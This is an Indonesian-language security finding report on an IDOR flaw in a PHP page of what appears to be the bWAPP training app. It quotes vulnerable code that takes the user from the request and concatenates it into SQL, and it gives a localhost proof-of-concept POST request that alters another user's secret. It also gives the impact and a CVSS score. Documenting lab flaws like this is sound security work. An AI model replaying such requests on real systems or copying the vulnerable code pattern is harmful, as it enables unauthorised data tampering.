# 03 — Insecure Direct Object Reference (IDOR)

## Informasi Temuan
- **File:** `insecure_direct_object_ref_1.php:53`
- **Kategori OWASP:** A01:2021 — Broken Access Control
- **CWE:** CWE-639 (Insecure Direct Object Reference)
- **Security Level:** Low (0)

## Deskripsi
Aplikasi menerima parameter `login` dari hidden form field dan menggunakannya untuk mengubah secret user tanpa verifikasi kepemilikan:

```php
// insecure_direct_object_ref_1.php line 47-53 (VULNERABLE)
if($_COOKIE["security_level"] != "1" && $_COOKIE["security_level"] != "2") 
{
    if(isset($_REQUEST["login"]) && $_REQUEST["login"])
    {
        $login = $_REQUEST["login"];  // <-- DI SINI! Diambil dari request!
        // ...
        $sql = "UPDATE users SET secret = '" . $secret . "' WHERE login = '" . $login . "'";
    }
}
```

Pada security level low, tidak ada token CSRF dan nilai `login` diambil dari `$_REQUEST` (POST parameter), bukan dari `$_SESSION`.

## Proof of Concept

### POST Request
```
POST /insecure_direct_object_ref_1.php HTTP/1.1
Host: localhost
Cookie: PHPSESSID=<session_bee>; security_level=0

secret=IDOR_HACKED&login=tonystark&action=change
```

### Hasil
- **Berhasil!** Secret user `tonystark` berhasil diubah oleh user `bee`.
- Response: `<font color="green">The secret has been changed!</font>`

## Dampak
- User dapat mengubah data milik user lain
- Privilege escalation potensial jika ada field role/admin
- Pelanggaran integritas data

## CVSS v3.1 (Sementara)
| Metrik | Nilai |
|---|---|
| AV | Network (N) |
| AC | Low (L) |
| PR | Low (L) |
| UI | None (N) |
| S | Unchanged (U) |
| C | None (N) |
| I | High (H) |
| A | None (N) |
| **Vector** | CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:N |
| **Skor** | **6.5 (Medium)** |
